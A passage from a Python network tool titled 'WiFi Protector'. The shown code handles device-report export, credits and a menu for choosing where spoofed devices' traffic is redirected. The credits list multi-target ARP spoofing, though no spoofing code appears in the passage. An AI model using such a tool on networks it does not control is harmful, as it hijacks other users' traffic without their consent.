    print(f"{Fore.CYAN}{'='*50}{Style.RESET_ALL}")
    print(f"{Fore.GREEN}1. CSV{Style.RESET_ALL}")
    print(f"{Fore.GREEN}2. JSON{Style.RESET_ALL}")
    
    choice = input(f"\n{Fore.CYAN}> {Style.RESET_ALL}").strip()
    
    devices = db_manager.get_all_devices()
    if not devices:
        print(f"{Fore.YELLOW}[!] No devices to export.{Style.RESET_ALL}")
        return
    
    timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
    
    if choice == '1':
        filename = f"device_report_{timestamp}.csv"
        try:
            import csv
            with open(filename, 'w', newline='') as f:
                writer = csv.writer(f)
                writer.writerow(['IP', 'MAC', 'Hostname', 'Vendor', 'Known', 'Last Seen'])
                for dev in devices:
                    writer.writerow([dev[1], dev[2], dev[3], dev[4], dev[5], dev[6]])
            print(f"{Fore.GREEN}[+] Report exported to {filename}{Style.RESET_ALL}")
        except Exception as e:
            print(f"{Fore.RED}[!] Export failed: {e}{Style.RESET_ALL}")
    elif choice == '2':
        filename = f"device_report_{timestamp}.json"
        try:
            report = {
                'timestamp': datetime.now().strftime('%Y-%m-%d %H:%M:%S'),
                'total_devices': len(devices),
                'devices': [{'ip': d[1], 'mac': d[2], 'hostname': d[3], 'vendor': d[4], 'known': d[5], 'last_seen': d[6]} for d in devices]
            }
            with open(filename, 'w') as f:
                json.dump(report, f, indent=2)
            print(f"{Fore.GREEN}[+] Report exported to {filename}{Style.RESET_ALL}")
        except Exception as e:
            print(f"{Fore.RED}[!] Export failed: {e}{Style.RESET_ALL}")

def settings_menu():
    """Settings menu with credits and website link."""
    print(f"\n{Fore.CYAN}[*] Settings & Credits{Style.RESET_ALL}")
    print(f"{Fore.CYAN}{'='*50}{Style.RESET_ALL}")
    print(f"{Fore.GREEN}1. Visit Developer Website{Style.RESET_ALL}")
    print(f"{Fore.GREEN}2. View Credits{Style.RESET_ALL}")
    print(f"{Fore.GREEN}3. Back to Main Menu{Style.RESET_ALL}")
    
    choice = input(f"\n{Fore.CYAN}> {Style.RESET_ALL}").strip()
    
    if choice == '1':
        print(f"{Fore.CYAN}[*] Opening https://dsmans0021.me/ ...{Style.RESET_ALL}")
        try:
            import webbrowser
            webbrowser.open("https://dsmans0021.me/")
        except Exception as e:
            print(f"{Fore.RED}[!] Could not open browser: {e}{Style.RESET_ALL}")
            print(f"{Fore.CYAN}[*] Please visit: https://dsmans0021.me/{Style.RESET_ALL}")
    elif choice == '2':
        print(f"\n{Fore.CYAN}{'='*50}{Style.RESET_ALL}")
        print(f"{Fore.CYAN}WiFi Protector - Advanced Network Tool{Style.RESET_ALL}")
        print(f"{Fore.CYAN}{'='*50}{Style.RESET_ALL}")
        print(f"{Fore.GREEN}Developer: {USERNAME}{Style.RESET_ALL}")
        print(f"{Fore.GREEN}Website: https://dsmans0021.me/{Style.RESET_ALL}")
        print(f"{Fore.GREEN}Version: 2.0{Style.RESET_ALL}")
        print(f"\n{Fore.YELLOW}Features:{Style.RESET_ALL}")
        print(f"{Fore.CYAN}- Live Network Scanning{Style.RESET_ALL}")
        print(f"{Fore.CYAN}- Multi-Target ARP Spoofing{Style.RESET_ALL}")
        print(f"{Fore.CYAN}- Custom Redirect Support{Style.RESET_ALL}")
        print(f"{Fore.CYAN}- Device Tracking & Database{Style.RESET_ALL}")
        print(f"{Fore.CYAN}- Real-time Device Discovery{Style.RESET_ALL}")
        print(f"{Fore.CYAN}{'='*50}{Style.RESET_ALL}")
        print(f"{Fore.YELLOW}Made with ❤️ by {USERNAME}{Style.RESET_ALL}")
        print(f"{Fore.CYAN}{'='*50}{Style.RESET_ALL}")

def select_redirect_target():
    """Select redirect target for device traffic."""
    global CURRENT_REDIRECT_URL
    
    print(f"\n{Fore.CYAN}[*] Select Redirect Target{Style.RESET_ALL}")
    print(f"{Fore.CYAN}{'='*50}{Style.RESET_ALL}")
    print(f"{Fore.GREEN}1. Middle Finger Gorilla{Style.RESET_ALL}")
    print(f"{Fore.GREEN}2. Custom Redirect{Style.RESET_ALL}")
    print(f"{Fore.YELLOW}3. Back to Settings{Style.RESET_ALL}")
    
    choice = input(f"\n{Fore.CYAN}> {Style.RESET_ALL}").strip()
    
    if choice == '1':
        CURRENT_REDIRECT_URL = REDIRECT_OPTIONS['1']['url']
        print(f"{Fore.GREEN}[+] Redirect target set to: Middle Finger Gorilla{Style.RESET_ALL}")
        print(f"{Fore.CYAN}[*] URL: {CURRENT_REDIRECT_URL}{Style.RESET_ALL}")
    elif choice == '2':
        custom_url = input(f"{Fore.CYAN}Enter custom redirect URL: {Style.RESET_ALL}").strip()
        if custom_url:
            CURRENT_REDIRECT_URL = custom_url
            REDIRECT_OPTIONS['2']['url'] = custom_url
            print(f"{Fore.GREEN}[+] Redirect target set to: Custom Redirect{Style.RESET_ALL}")
            print(f"{Fore.CYAN}[*] URL: {CURRENT_REDIRECT_URL}{Style.RESET_ALL}")
        else:
            print(f"{Fore.RED}[!] Invalid URL.{Style.RESET_ALL}")
    elif choice == '3':
        return
    else:
        print(f"{Fore.RED}[!] Invalid choice.{Style.RESET_ALL}")

# ----------------------------------------------------------------------
#   Run the Application
# ----------------------------------------------------------------------
if __name__ == "__main__":
    # Must run as administrator
    if not ctypes.windll.shell32.IsUserAnAdmin():
        print(f"{Fore.RED}[!] Please run the script as administrator (Run as Administrator).{Style.RESET_ALL}")
        sys.exit(1)

    # Setup signal for cleanup on Ctrl+C - disabled to allow proper KeyboardInterrupt handling
    # import signal
    # signal.signal(signal.SIGINT, lambda sig, frame: cleanup(exit_app=False))

    try:
        main_menu()
    except Exception as e:
        print(f"{Fore.RED}[!] Fatal error: {e}{Style.RESET_ALL}")
        sys.exit(1)
